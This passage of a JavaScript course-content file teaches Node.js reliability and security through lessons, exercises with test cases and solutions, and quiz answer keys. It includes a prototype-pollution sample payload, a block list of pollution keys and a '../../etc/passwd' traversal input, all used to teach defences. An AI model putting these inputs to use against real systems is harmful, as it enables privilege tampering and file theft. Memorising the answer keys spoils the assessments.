          commonMistakes: ['Putting `const cache = new Map()` in global scope with zero eviction or TTL!', 'Running a 10-second burst test without watching heap after forced GC settles.'],
          terminology: [
            { term: 'monitorEventLoopDelay', definition: 'Native `node:perf_hooks` high-resolution histogram measuring main-thread congestion in nanoseconds.' },
            { term: 'Three-Snapshot Diff', definition: 'Profiling technique comparing heap allocation deltas across warm runs cleanly to uncover retained leaked objects.' }
          ],
          code: `function runBoundedCache(keys, maxCap = 3) {\n  const map = new Map();\n  for (const k of keys) {\n    if (map.has(k)) map.delete(k);\n    map.set(k, true);\n    if (map.size > maxCap) map.delete(map.keys().next().value);\n  }\n  return Array.from(map.keys());\n}\nconsole.log('bounded LRU:', JSON.stringify(runBoundedCache(['k1', 'k2', 'k3', 'k4', 'k2'], 3)));`,
          expectedOutput: 'bounded LRU: ["k3","k4","k2"]',
          lineByLine: [
            { line: 'map.delete(map.keys().next().value)', explanation: 'Leverages JS `Map` insertion order to evict oldest key in O(1) cleanly!' }
          ],
          exercise: {
            title: 'Bounded O(1) Node Map Cache Evictor',
            question: 'Write `lruInsert(keys, cap)` using JS `Map` insertion-order eviction with `cap = 2` over comma keys from `stdin` (`a,b,c,a`) -> `["c","a"]`.',
            requirements: ['Refresh key recency on hit cleanly', 'Cap total entries strictly `<= 2`'],
            starterCode: `function lruInsert(keys, cap = 2) {\n  // TODO\n}\nconsole.log(JSON.stringify(lruInsert((stdin || 'a,b,c,a').trim().split(','), 2)));`,
            hint: 'On key touch: `map.delete(k); map.set(k, 1); if (map.size > cap) map.delete(map.keys().next().value);`.',
            testCases: [
              { input: 'a,b,c,a', expectedOutput: '["c","a"]' },
              { input: 'x,y,z', expectedOutput: '["y","z"]' }
            ],
            solutionCode: `function lruInsert(keys, cap = 2) {\n  const m = new Map();\n  for (const k of keys) {\n    if (m.has(k)) m.delete(k);\n    m.set(k, 1);\n    if (m.size > cap) m.delete(m.keys().next().value);\n  }\n  return Array.from(m.keys());\n}\nconsole.log(JSON.stringify(lruInsert((stdin || 'a,b,c,a').trim().split(','), 2)));`,
            solutionExplanation: 'Prevents unbounded `new Map()` heap exhaustion cleanly in O(1) per insert.'
          },
          mcqs: [
            { q: 'Simplest zero-dependency way in JavaScript to turn a growing `new Map()` cache into a fixed-cap LRU cache cleanly?', opts: ['Sort array every hit', 'Re-insert touched keys (`map.delete(k); map.set(k, v)`) and evict `map.keys().next().value` cleanly when `size > cap`!', 'Use `WeakSet` on strings', 'Clear every minute'], ans: 1, exp: 'JS `Map` preserves exact insertion order cleanly in O(1)!' },
            { q: 'Why does `new WeakMap()` NOT fix memory leaks for cached API URL string keys like `"/api/tracks"`?', opts: ['Strings are slow', '`WeakMap` keys MUST be garbage-collectable Objects/Symbols—JavaScript throws `TypeError` on primitive string keys!', 'Needs async', 'Holds RAM forever'], ans: 1, exp: 'Use bounded LRU `Map` cleanly for string keys.' },
            { q: 'Built-in Node `perf_hooks` monitor alerting you BEFORE blocked CPU loops degrade user latency?', opts: ['`process.uptime()`', '`monitorEventLoopDelay()` (`percentile(99)`)!', '`console.time()`', '`os.freemem()`'], ans: 1, exp: 'Direct signal of saturated main event-loop ticks.' },
            { q: 'How do engineers safely capture a V8 heap snapshot on demand cleanly inside Node WITHOUT shipping insecure exposed ports publicly?', opts: ['Open `--inspect=0.0.0.0:9229` on internet (NEVER!)', 'Use `v8.writeHeapSnapshot()` locally/authenticated or bind `--inspect=127.0.0.1` via SSH port-forward!', 'Log RAM array', 'Print `JSON`'], ans: 1, exp: 'EXPOSING `--inspect=0.0.0.0` PUBLICLY GRANTS INSTANT UNRESTRICTED RCE TO ATTACKERS!!' },
            { q: 'Memory clue indicating a genuine leak rather than ordinary V8 lazy garbage-collection sawtooth growth?', opts: ['Spikes up then drops smoothly back down', 'Steady monotonic baseline floor climb after consecutive GC cycles across equal load batches!', '10MB start', 'Fast startup'], ans: 1, exp: 'Normal JS memory climbs & drops cleanly like a sawtooth wave.' }
          ]
        },
        {
          id: 'node-supply-chain-security',
          title: 'Supply-Chain Security, `npm ci`, Lockfiles & Node Permission Model',
          chapterTitle: 'Chapter 4: Reliability & Scaling',
          difficulty: 'Intermediate',
          estimatedMinutes: 16,
          subtopics: ['Deterministic builds with npm ci', 'Preventing malicious postinstall scripts', 'Prototype pollution defenses', 'Experimental Node --permission sandbox'],
          shortSummary: 'Lock deterministic dependency builds via `npm ci` + `package-lock.json`, avoid unsafe `Object.assign`/prototype pollution, and audit `npm audit` cleanly.',
          whyImportant: 'Running plain `npm install` in CI silently pulls newer un-audited transitive releases cleanly bypassing lockfiles unless `npm ci` is enforced!',
          realWorldUse: 'Hardened Docker CI pipelines, fintech compliance, and untrusted JSON merge guards.',
          explanation: [
            'Always commit `package-lock.json` (`pnpm-lock.yaml`) and run `npm ci` strictly in CI/Docker builds so exact SHA integrity hashes verify before installing.',
            'Guard deep object merges safely against `__proto__` / `constructor` / `prototype` keys cleanly (`Object.hasOwn` or `new Map()`, never blind recursive merges!).'
          ],
          howItWorks: 'Node’s permission flag (`node --permission --allow-fs-read=./data`) offers coarse capability sandboxing for untrusted plugin runners alongside OS containers.',
          syntax: `// Deep merge defense: skip ['__proto__', 'constructor', 'prototype']!\n// CI Docker: npm ci --omit=dev --ignore-scripts`,
          keyRules: ['Use `npm ci` cleanly in CI & production Docker builds.', 'Sanitize recursive merge keys against `__proto__` / `constructor` / `prototype` prototype pollution!'],
          commonMistakes: ['Putting `npm install` inside Dockerfiles instead of `npm ci --omit=dev` breaks reproducibility and pulls devDeps cleanly!', 'Performing naive recursive `merge(target, JSON.parse(req.body))` without blocking `__proto__`!'],
          terminology: [
            { term: 'npm ci', definition: 'Clean reproducible installer verifying `package-lock.json` exact versions and SHA integrity hashes.' },
            { term: 'Prototype Pollution', definition: 'Attack injecting `__proto__` payloads into recursive object merges to corrupt `Object.prototype` globals.' }
          ],
          code: `function safeShallowPick(untrusted, allowedKeys) {\n  const out = Object.create(null);\n  for (const k of allowedKeys) {\n    if (Object.hasOwn(untrusted, k)) out[k] = untrusted[k];\n  }\n  return out;\n}\nconst evil = JSON.parse('{"name":"Ada","__proto__":{"isAdmin":true}}');\nconsole.log('picked:', JSON.stringify(safeShallowPick(evil, ['name'])));`,
          expectedOutput: 'picked: {"name":"Ada"}',
          lineByLine: [
            { line: 'Object.hasOwn(untrusted, k) + allowedKeys', explanation: 'Ignores `__proto__` and unpermitted fields completely when reading untrusted JSON.' }
          ],
          exercise: {
            title: 'Prototype-Pollution Key Blocker',
            question: 'Write `safeKey(key)` returning `"BLOCK"` if `key` is `"__proto__"`, `"constructor"`, or `"prototype"`, else `"ALLOW"` (`stdin`).',
            requirements: ['Block all 3 classic JS prototype-pollution keys cleanly', 'Read key name from `stdin`'],
            starterCode: `const BAD = new Set(['__proto__', 'constructor', 'prototype']);\nfunction safeKey(k) {\n  // TODO\n}\nconsole.log(safeKey((stdin || '__proto__').trim()));`,
            hint: 'Return `BAD.has(k) ? "BLOCK" : "ALLOW"`.',
            testCases: [
              { input: '__proto__', expectedOutput: 'BLOCK' },
              { input: 'constructor', expectedOutput: 'BLOCK' },
              { input: 'theme', expectedOutput: 'ALLOW' }
            ],
            solutionCode: `const BAD = new Set(['__proto__', 'constructor', 'prototype']);\nfunction safeKey(k) {\n  return BAD.has(k) ? 'BLOCK' : 'ALLOW';\n}\nconsole.log(safeKey((stdin || '__proto__').trim()));`,
            solutionExplanation: 'Prevents prototype tampering inside dynamic object updates and merges.'
          },
          mcqs: [
            { q: 'Why MUST production Dockerfiles and GitHub Actions CI run `npm ci` instead of `npm install`?', opts: ['Shorter word', '`npm ci` strictly installs exact `package-lock.json` versions/hashes cleanly, failing immediately if `package.json` drifted—`npm install` mutates lockfiles!', 'Installs faster always', 'Skips CSS'], ans: 1, exp: 'Reproducible deterministic builds prevent supply-chain drift.' },
            { q: 'Three object property names a recursive JS merge helper MUST ALWAYS reject cleanly to stop Prototype Pollution?', opts: ['`id`, `name`, `key`', '`__proto__`, `constructor`, and `prototype`!', '`length`, `toString`, `value`', '`null`, `undefined`, `NaN`'], ans: 1, exp: 'Even better: store arbitrary dynamic dictionaries inside ES `new Map()`!' },
            { q: 'Docker best practice keeping heavy test compilers (`vitest`, `playwright`) out of live production containers?', opts: ['Delete tests manually', 'Pass `npm ci --omit=dev` cleanly in the final multi-stage runtime image!', 'Put in `.gitignore`', 'Use `eval`'], ans: 1, exp: 'Slashes image attack surface and container startup size.' },
            { q: 'Why should untrusted user uploads or dynamic `JSON` NEVER be passed into `eval()`, `new Function()`, or dynamic `require(userStr)`?', opts: ['Slow parse', 'Direct arbitrary Remote Code Execution (RCE) vulnerability—ALWAYS use pure `JSON.parse()`!', 'Throws TypeScript warning', 'Bad style only'], ans: 1, exp: 'Never treat untrusted data as executable code.' },
            { q: 'Quick Node CLI check reviewing known CVE vulnerabilities in your installed dependency tree?', opts: ['`npm outdated`', '`npm audit` (paired cleanly with automated Dependabot/Renovate PRs)!', '`npm start`', '`node -v`'], ans: 1, exp: 'Prioritize runtime/reachable production dependencies (`npm audit --omit=dev`).' }
          ]
        },
        {
          id: 'node-architecture-clean-layers',
          title: 'Clean Node Backend Layering (Routes -> Controllers -> Services -> DB)',
          chapterTitle: 'Chapter 4: Reliability & Scaling',
          difficulty: 'Intermediate',
          estimatedMinutes: 18,
          subtopics: ['Separating HTTP parsing from business logic', 'Testable pure Services & Repositories', 'Dependency injection for easy testing', 'Zero req/res inside services!'],
          shortSummary: 'Keep HTTP handlers razor-thin (`parse input -> call Service -> map HTTP status`), pushing domain rules into plain `Service` functions that never import `req`/`res` and stay trivially testable.',
          whyImportant: 'Stuffing SQL queries, JWT formatting, Stripe APIs, and `res.status(200)` all inside 300-line route handlers makes unit testing impossible without booting full HTTP servers!',
          realWorldUse: 'Maintainable Node microservices, Express/Fastify APIs, and clean modular monoliths.',
          explanation: [
            'Follow strict layer responsibilities: Route/Controller parses & validates HTTP (`req` -> DTO -> `res`); Service executes business invariants cleanly without touching HTTP; Repository encapsulates parameterized SQL.',
            'Because `Service` receives dependencies (`{ dbRepo, hasher }`) cleanly or uses clean exports, unit specs test tricky pricing/auth rules in <1ms without Express or Postgres!'
          ],
          howItWorks: 'Throw clean domain `AppError(status, code)` inside Services while the HTTP boundary translates them once uniformly.',
          syntax: `// HTTP Controller: const dto = Schema.parse(req.body); const out = await trackService.save(dto);\n// Service: ZERO imports of express req/res!`,
          keyRules: ['Keep `req` & `res` strictly inside HTTP/Controller edges—never pass `req`/`res` into Services or DB Repositories!', 'Validate external HTTP inputs right at the Controller boundary cleanly.'],
          commonMistakes: ['Passing `res` deeply into `authService.login(req, res)` couples core authentication forever to Express HTTP objects!', 'Calling `pool.query(...)` raw SQL straight inside route middleware callbacks.'],
          terminology: [
            { term: 'HTTP Boundary Separation', definition: 'Keeping framework `req`/`res` plumbing out of domain business Services so core rules unit-test cleanly.' },
            { term: 'Repository Pattern', definition: 'Data-access layer encapsulating parameterized SQL queries cleanly behind clear typed method interfaces.' }
          ],
          code: `function calculateTrackDiscountService({ priceCents, isStudent, couponPct }) {\n  const pct = Math.min(50, (isStudent ? 20 : 0) + couponPct);\n  return Math.max(0, Math.round(priceCents * (1 - pct / 100)));\n}\nconsole.log('student+10%:', calculateTrackDiscountService({ priceCents: 10000, isStudent: true, couponPct: 10 }));`,
          expectedOutput: 'student+10%: 7000',
          lineByLine: [
            { line: 'Math.min(50, ...)', explanation: 'Enforces 50% max stacked discount rule cleanly inside pure Service testable in <1ms with zero Express/DB.' }
          ],
          exercise: {
            title: 'Pure HTTP-Free Service Rule',
            question: 'Write `computeCreditService(cents, bonusPct)` capping `bonusPct` at `25%` (`stdin`: `2000:40` -> `2500`, `2000:10` -> `2200`).',
            requirements: ['Clamp bonus cleanly `<= 25` inside pure service logic', 'Read `cents:pct` from `stdin`'],
            starterCode: `function computeCredit(cents, pct) {\n  // TODO\n}\nconst [c, p] = (stdin || '2000:40').trim().split(':').map(Number);\nconsole.log(computeCredit(c, p));`,
            hint: 'Compute `capped = Math.min(25, Math.max(0, pct))` then `Math.round(cents * (1 + capped / 100))`.',
            testCases: [
              { input: '2000:40', expectedOutput: '2500' },
              { input: '2000:10', expectedOutput: '2200' }
            ],
            solutionCode: `function computeCredit(cents, pct) {\n  const capped = Math.min(25, Math.max(0, pct));\n  return Math.round(cents * (1 + capped / 100));\n}\nconst [c, p] = (stdin || '2000:40').trim().split(':').map(Number);\nconsole.log(computeCredit(c, p));`,
            solutionExplanation: 'Demonstrates clean framework-free domain business logic ready for instant `node:test` specs.'
          },
          mcqs: [
            { q: 'Why NEVER pass Express/Node `req` and `res` objects directly down into `checkoutService.process(req, res)`?', opts: ['Slow RAM', 'Couples business logic tightly to HTTP transport—breaking reuse from CLI/Workers/Queues and forcing fake `res` mocks in unit tests!', 'Throws syntax error', 'Disables TLS'], ans: 1, exp: 'Extract plain DTO objects right at Controller edge cleanly.' },
            { q: 'Three clear layers organizing scalable Node backends cleanly from outside in?', opts: ['SQL -> CSS -> UI', 'Controllers (HTTP boundary + schema validation) -> Services (business rules) -> Repositories (parameterized SQL/DB)!', 'Globals -> Timers -> JSON', 'Middleware only'], ans: 1, exp: 'Clean separation stays readable as routes multiply.' },
            { q: 'Where should dynamic `?sort=price` query string validation against safe column names live cleanly?', opts: ['In SQL string raw', 'Validate against an explicit allow-list at Controller/Repository boundary cleanly before SQL builds!', 'Ignore order', 'In client HTML'], ans: 1, exp: 'Stops column-name SQL injection safely.' },
            { q: 'Why inject `{ mailer, repo }` cleanly into Service factories during tests instead of monkey-patching `node_modules`?', opts: ['No modules exist', 'Lightweight explicit dependency injection tests error/retry branches deterministically in milliseconds!', 'Saves disk', 'Adds CSS'], ans: 1, exp: 'Pairs smoothly with `node:test` zero-mock purity.' },
            { q: 'What happens if a Repository returns raw Postgres rows containing `password_hash` straight out of `createService.getProfile()`?', opts: ['Auto-stripped by JSON', 'Controller DTO mapping or explicit SQL `SELECT id, name, role` must project safe columns so hashes NEVER leave the backend!', 'Encrypted in Node', 'Blocked by browser'], ans: 1, exp: 'Prefer explicit column lists (`SELECT id, email, role`) over `SELECT *` everywhere!' }
          ]
        },
        {
          id: 'node-diagnostics-health-metrics',
          title: 'Health Checks (`/healthz` vs `/readyz`), Metrics & Deployment Readiness',
          chapterTitle: 'Chapter 4: Reliability & Scaling',
          difficulty: 'Intermediate',
          estimatedMinutes: 16,
          subtopics: ['Liveness /healthz vs Readiness /readyz', 'Checking DB latency with timeout cleanly', 'Zero cascading restart loops', 'Graceful 503 during shutdown drain'],
          shortSummary: 'Separate fast process Liveness (`/healthz`) from dependency Readiness (`/readyz`), flipping `/readyz` to `503` the instant `SIGTERM` arrives cleanly before stopping traffic.',
          whyImportant: 'Calling `SELECT 1` on Postgres inside Kubernetes `livenessProbe` causes cascading cluster death spirals whenever the DB briefly blips—check dependencies STRICTLY inside `/readyz`!',
          realWorldUse: 'Kubernetes probes, Docker Compose `HEALTHCHECK`, and uptime monitoring.',
          explanation: [
            '`GET /healthz` (Liveness) stays ultra-light: responds `200` instantaneously if the Node process event loop is alive (zero DB dependency!).',
            '`GET /readyz` (Readiness) verifies DB/Redis readiness quickly (with a tight timeout!) AND immediately flips to `503` as soon as `isShuttingDown` triggers on `SIGTERM`!'
          ],
          howItWorks: 'Returning `503` on `/readyz` instructs load balancers to pull that pod cleanly out of rotation BEFORE active requests drain and close.',
          syntax: `app.get('/healthz', (_, res) => res.status(200).json({ ok: true }));\napp.get('/readyz', async (_, res) => res.status(draining || !dbOk ? 503 : 200).json({ ready: !draining && dbOk }));`,
          keyRules: ['Keep Liveness `/healthz` strictly free of external DB/Redis calls.', 'Flip Readiness `/readyz` to `503` first on `SIGTERM` before draining sockets.'],
          commonMistakes: ['Putting `await db.query("SELECT 1")` inside `livenessProbe` restarts EVERY healthy pod cleanly into crash-loops during a 2-second DB failover!'],
          terminology: [
            { term: 'Liveness (/healthz)', definition: 'Probe checking solely if the process itself is responsive—restarting pods only on deadlocks.' },
            { term: 'Readiness (/readyz)', definition: 'Probe deciding whether load balancers should route live traffic (`200`) or pull the pod temporarily (`503`).' }
          ],
          code: `function evaluateProbes({ loopResponsive, dbConnected, shuttingDown }) {\n  return {\n    liveness: loopResponsive ? 200 : 500,\n    readiness: loopResponsive && dbConnected && !shuttingDown ? 200 : 503\n  };\n}\nconsole.log('db blip:', JSON.stringify(evaluateProbes({ loopResponsive: true, dbConnected: false, shuttingDown: false })));\nconsole.log('draining:', JSON.stringify(evaluateProbes({ loopResponsive: true, dbConnected: true, shuttingDown: true })));`,
          expectedOutput: 'db blip: {"liveness":200,"readiness":503}\ndraining: {"liveness":200,"readiness":503}',
          lineByLine: [
            { line: 'liveness: loopResponsive ? 200 : 500', explanation: 'DB blip pulls pod out of traffic (`503` readiness) WITHOUT killing & restarting healthy pods!' }
          ],
          exercise: {
            title: 'Kubernetes Liveness vs Readiness Evaluator',
            question: 'Evaluate `dbUp|draining` from `stdin` (`false|false` -> `live=200,ready=503`, `true|true` -> `live=200,ready=503`, `true|false` -> `live=200,ready=200`).',
            requirements: ['Keep `live=200` regardless of transient DB blips', 'Return `ready=503` whenever DB down OR shutting down cleanly'],
            starterCode: `function probes(dbUp, draining) {\n  // TODO\n}\nconst [d, dr] = (stdin || 'false|false').trim().split('|');\nconsole.log(probes(d === 'true', dr === 'true'));`,
            hint: 'Compute `ready = dbUp && !draining ? 200 : 503` cleanly while `live = 200`.',
            testCases: [
              { input: 'false|false', expectedOutput: 'live=200,ready=503' },
              { input: 'true|true', expectedOutput: 'live=200,ready=503' },
              { input: 'true|false', expectedOutput: 'live=200,ready=200' }
            ],
            solutionCode: `function probes(dbUp, draining) {\n  const ready = dbUp && !draining ? 200 : 503;\n  return 'live=200,ready=' + ready;\n}\nconst [d, dr] = (stdin || 'false|false').trim().split('|');\nconsole.log(probes(d === 'true', dr === 'true'));`,
            solutionExplanation: 'Prevents cascading pod restart storms during brief DB failovers or rolling deploys.'
          },
          mcqs: [
            { q: 'Why does calling `await pool.query("SELECT 1")` inside Kubernetes `livenessProbe` trigger cluster-wide outages during a 3s DB blip?', opts: ['Slow TCP', 'Failing liveness kills & restarts EVERY healthy Node pod endlessly cleanly right when the DB needs stability—put DB checks strictly in `readinessProbe`!', 'Crashes SQL', 'Deletes ENV'], ans: 1, exp: 'Separate Liveness (am I hung?) strictly from Readiness (can I serve traffic?).' },
            { q: 'First flag an API server MUST flip inside `process.on("SIGTERM")` BEFORE stopping HTTP listeners cleanly?', opts: ['Delete logs', 'Set `isDraining = true` so `/readyz` immediately emits `503` telling load balancers to stop sending new requests!', 'Kill Redis', 'Run GC'], ans: 1, exp: 'Zero dropped packets during rolling Kubernetes/ECS deploys.' },
            { q: 'Important safety rule on `SELECT 1` readiness queries inside `/readyz`?', opts: ['Unlimited timeout', 'Wrap with a crisp tight timeout (e.g. `1500ms`) so a hanging firewall never holds probe connections open indefinitely!', 'Skip HTTP', 'Cache 1 hour'], ans: 1, exp: 'Un-timed readiness probes fail health timers late.' },
            { q: 'Status code emitted by `/readyz` while gracefully draining or waiting on DB startup?', opts: ['`200 OK`', '`503 Service Unavailable`!', '`404 Not Found`', '`301`'], ans: 1, exp: 'Standard orchestrator readiness signal.' },
            { q: 'What lightweight telemetry keeps `/readyz` safe from leaking sensitive infrastructure info publicly?', opts: ['Print DB password', 'Expose internal `/readyz` on private internal port or return strictly boolean `{ status: "degraded" }` without host/IP errors!', 'Return `err.stack`', 'Put in cookies'], ans: 1, exp: 'Never expose internal DB endpoints publicly on health JSON.' }
          ]
        }
      ]
    },
    {
      id: 'node-m5-projects-interview',
      title: 'Module 5: Projects & Senior Node.js Engineering Interview Prep',
      description: 'Senior Node.js system interview prep plus Beginner, Intermediate, and Capstone Node backend engineering projects.',
      topics: [
        {
          id: 'node-interview-prep',
          title: 'Top Node.js Interview Questions (Event Loop, Streams Backpressure, Security, Shutdown)',
          chapterTitle: 'Chapter 5: Assessments & Projects',
          difficulty: 'Advanced',
          estimatedMinutes: 25,
          subtopics: ['Event Loop microtask starvation & libuv', 'pipeline() error/backpressure cleanup', 'Path traversal sibling bypasses & execFile', 'Graceful SIGTERM & keepAliveTimeout'],
          shortSummary: 'Synthesize core production Node.js engineering mastery cleanly: event-loop scheduling, `stream/promises` backpressure, security defenses, and zero-downtime server hygiene.',
          whyImportant: 'Senior backend interviews drill directly on real production scars: leaking EventEmitters, 502 ALB keep-alive timeouts, `path.resolve` sibling tricks, and `stream/promises` cleanup.',
          realWorldUse: 'Backend/Full-Stack Node.js technical interviews and production architecture reviews.',
          explanation: [
            'Explain cleanly WHY Node excels at concurrent I/O (`epoll`/`kqueue`) while stumbling on un-offloaded CPU loops—and exact `worker_threads` pool trade-offs.',
            'Highlight crisp security defaults: `scrypt` over SHA-256, `execFile` over `exec`, `path.sep` trailing checks, and `AsyncLocalStorage` context propagation.'
          ],
          howItWorks: 'Validates core backend invariants cleanly across deterministic verification logic.',
          syntax: `// Node Mastery: Non-blocking I/O -> stream pipeline -> path+sep -> execFile -> SIGTERM drain`,
          keyRules: ['Use `pipeline()` + `AbortSignal` instead of raw `.pipe()`.', 'Never expose `process.env` secrets or fallback strings in prod configs.'],
          commonMistakes: ['Explaining `cluster` fixes I/O, or leaving synchronous fs/crypto calls inside HTTP request handlers.'],
          terminology: [
            { term: 'Backpressure Cleanup', definition: '`pipeline()` handling automatic pause/drain plus error teardown across chained streams cleanly.' },
            { term: 'Defense-in-Depth Config', definition: 'Fail-fast schema checks paired with redacted structured logs cleanly.' }
          ],
          code: `function nodeInterviewMatrix(key) {\n  const m = {\n    streamCopy: 'await pipeline(rs, transform, ws)',\n    pathCheck: 'resolved.startsWith(base + path.sep)',\n    spawnCli: 'execFile(bin, [arg], { shell: false })',\n    alb502: 'server.keepAliveTimeout > proxyIdleTimeout'\n  };\n  return m[key] || 'AsyncLocalStorage + SIGTERM drain';\n}\nconsole.log(nodeInterviewMatrix('streamCopy'));\nconsole.log(nodeInterviewMatrix('alb502'));`,
          expectedOutput: 'await pipeline(rs, transform, ws)\nserver.keepAliveTimeout > proxyIdleTimeout',
          lineByLine: [
            { line: 'nodeInterviewMatrix(...)', explanation: 'Distills exact production solutions to top Node engineering interview scenarios.' }
          ],
          exercise: {
            title: 'Node Production Fix Matcher',
            question: 'Map `"pipeLeak"` -> `"pipeline"`, `"siblingBypass"` -> `"trailingSep"`, `"alb502"` -> `"keepAliveTimeout"` cleanly from `stdin`.',
            requirements: ['Identify exact Node API/config fix per scenario', 'Read scenario key cleanly from `stdin`'],
            starterCode: `function nodeFix(issue) {\n  // TODO\n}\nconsole.log(nodeFix((stdin || 'pipeLeak').trim()));`,
            hint: 'Lookup map for `"pipeLeak"`, `"siblingBypass"`, and `"alb502"`.',
            testCases: [
              { input: 'pipeLeak', expectedOutput: 'pipeline' },
              { input: 'siblingBypass', expectedOutput: 'trailingSep' },
              { input: 'alb502', expectedOutput: 'keepAliveTimeout' }
            ],
            solutionCode: `function nodeFix(issue) {\n  const m = { pipeLeak: 'pipeline', siblingBypass: 'trailingSep', alb502: 'keepAliveTimeout' };\n  return m[issue] || 'workerPool';\n}\nconsole.log(nodeFix((stdin || 'pipeLeak').trim()));`,
            solutionExplanation: 'Consolidates core Node runtime, filesystem security, and HTTP resilience rules.'
          },
          mcqs: [
            { q: 'Why does `await pipeline(src, dest)` from `node:stream/promises` replace raw `src.pipe(dest)` cleanly everywhere modern?', opts: ['Larger RAM buffer', 'Automatically destroys EVERY stream cleanly on error/abort and prevents descriptor leaks!', 'Disables gzip', 'Runs synchronous'], ans: 1, exp: 'Safe, clean async/await stream orchestration.' },
            { q: 'Security bug in `target.startsWith("/srv/uploads")` without appending `path.sep`?', opts: ['No issue', 'Permits sibling directory traversal into `/srv/uploads-private/keys.json`!', 'Breaks UTF-8', 'Slows disk'], ans: 1, exp: 'Always include `+ path.sep` on canonical containment checks!' },
            { q: 'Cleanest fix when Node behind AWS ALB returns sporadic HTTP 502 responses under idle socket reuse?', opts: ['Restart server hourly', 'Configure `server.keepAliveTimeout` cleanly higher than the load balancer’s idle timeout (e.g. `65000ms > 60000ms`)!', 'Disable keepAlive', 'Add clusters'], ans: 1, exp: 'Prevents socket close races completely.' },
            { q: 'Why NEVER compare webhook HMAC digests with `sig === expected` or hash passwords with `sha256`?', opts: ['Both slower', '`===` leaks timing side-channels (`crypto.timingSafeEqual` after length check!) and `sha256` cracks fast on GPUs (`crypto.scrypt`)!', 'Syntax error', 'Fails CORS'], ans: 1, exp: 'Use memory-hard KDFs for passwords and constant-time equality for secrets.' },
            { q: 'What happens to concurrent request logs if you store `requestId` in a plain module variable `let activeId` instead of `AsyncLocalStorage`?', opts: ['Works identically', 'Overlapping concurrent requests overwrite `activeId` mid-`await`, scrambling trace logs across users!', 'Faster logs', 'Sorts JSON'], ans: 1, exp: '`AsyncLocalStorage` binds context cleanly per async execution chain.' }
          ]
        },
        {
          id: 'node-project-beginner',
          title: 'Project 1 (Beginner): Path-Safe Static File Validator & CLI Spec Auditor',
          chapterTitle: 'Chapter 5: Assessments & Projects',
          difficulty: 'Beginner',
          estimatedMinutes: 25,
          subtopics: ['Canonical path containment', 'MIME type allow-list mapping', 'Non-zero CLI exit code formatting'],
          shortSummary: 'Build a safe Node CLI/static-asset guard resolving relative paths strictly within `/srv/public/`, rejecting traversal/dotfiles cleanly, and assigning MIME types safely.',
          whyImportant: 'Even basic static asset servers must reject `.env` dotfiles and `../` traversal escapes cleanly before calling `fs`.',
          realWorldUse: 'Static file servers, CLI upload validators, and doc site builders.',
          explanation: ['Normalize POSIX paths, block `..` escapes + hidden dotfiles (`.env`, `.git`), and resolve strictly allow-listed MIME content types cleanly.'],
          howItWorks: 'Resolves segments cleanly on stack before inspecting hidden dotfile segments and `.html`/`.css`/`.js`/`.json` MIME allow-list.',
          syntax: `if (target.split('/').some((seg) => seg.startsWith('.'))) return { status: 403 };`,
          keyRules: ['Reject dotfiles (`.env`, `.git`) and traversal escapes cleanly.', 'Default unknown file types conservatively cleanly (`404` or `application/octet-stream` with `nosniff`).'],
          commonMistakes: ['Allowing hidden `.env` or `.git/config` files inside served static roots!'],
          terminology: [{ term: 'Dotfile Block', definition: 'Denying `.env` / `.git` access cleanly across static file routes.' }],
          code: `function serveSafeStatic(rel) {\n  const stk = [];\n  for (const s of ('/srv/public/' + rel).split('/')) {\n    if (!s || s === '.') continue;\n    if (s.startsWith('.') && s !== '..') return { status: 403, reason: 'DOTFILE' };\n    if (s === '..') stk.pop(); else stk.push(s);\n  }\n  const full = '/' + stk.join('/');\n  if (!full.startsWith('/srv/public/')) return { status: 403, reason: 'TRAVERSAL' };\n  return { status: 200, path: full };\n}\nconsole.log('env:', JSON.stringify(serveSafeStatic('.env')));\nconsole.log('ok:', JSON.stringify(serveSafeStatic('styles/app.css')));`,
          expectedOutput: 'env: {"status":403,"reason":"DOTFILE"}\nok: {"status":200,"path":"/srv/public/styles/app.css"}',
          lineByLine: [
            { line: "s.startsWith('.') && s !== '..'", explanation: 'Blocks `.env` and `.git/config` static exposure cleanly.' }
          ],
          exercise: {
            title: 'Static Root + Dotfile Firewall',
            question: 'Check `rel` from `stdin` against `/srv/public/`: print `403:DOTFILE` for `.env`/`.git`, `403:TRAVERSAL` if escaping root, else `200:/srv/public/<clean>` (`stdin`: `js/app.js`).',
            requirements: ['Reject hidden dot-prefixed file/folder segments', 'Verify strict `/srv/public/` prefix containment'],
            starterCode: `function checkStatic(rel) {\n  // TODO\n}\nconsole.log(checkStatic((stdin || 'js/app.js').trim()));`,
            hint: 'Walk normalized segments, check dotfile first, then verify `/srv/public/` prefix.',
            testCases: [
              { input: 'js/app.js', expectedOutput: '200:/srv/public/js/app.js' },
              { input: '.env', expectedOutput: '403:DOTFILE' },
              { input: '../../etc/passwd', expectedOutput: '403:TRAVERSAL' }
            ],
            solutionCode: `function checkStatic(rel) {\n  const stk = [];\n  for (const s of ('/srv/public/' + rel).split('/')) {\n    if (!s || s === '.') continue;\n    if (s === '..') { stk.pop(); continue; }\n    if (s.startsWith('.')) return '403:DOTFILE';\n    stk.push(s);\n  }\n  const full = '/' + stk.join('/');\n  return full.startsWith('/srv/public/') ? '200:' + full : '403:TRAVERSAL';\n}\nconsole.log(checkStatic((stdin || 'js/app.js').trim()));`,
            solutionExplanation: 'Prevents both dotfiles exposure and directory traversal escapes cleanly.'
          },
          mcqs: [
            { q: 'Why block dot-prefixed segments (`.env`, `.git`, `.ssh`) inside static file handlers cleanly?', opts: ['Invalid filenames', 'Prevents accidental exposure of environment credentials and git history on misconfigured deploy roots!', 'CSS breaks', 'Slows `fs`'], ans: 1, exp: 'Defense-in-depth static asset protection.' },
            { q: 'Always pair static binary downloads with which header blocking browser script sniffing?', opts: ['`X-Powered-By`', '`X-Content-Type-Options: nosniff`!', '`Access-Control`', '`Keep-Alive`'], ans: 1, exp: 'Stops disguised HTML uploads from executing as scripts cleanly.' },
            { q: 'Why serve big static assets (`video.mp4`) using `fs.createReadStream()` + `pipeline()` rather than `fs.readFile()`?', opts: ['No `await`', 'Streams chunks smoothly at tiny constant RAM instead of buffering gigabytes in heap!', 'Adds gzip auto', 'Skips paths'], ans: 1, exp: 'Supports HTTP `Range` video seeking cleanly too.' },
            { q: 'Node ESM helper getting current script folder accurately regardless where CLI runs from?', opts: ['`process.cwd()`', '`import.meta.dirname`!', '`process.env.HOME`', '`__dirname`'], ans: 1, exp: 'Cleanly resolves sibling asset directories everywhere.' },
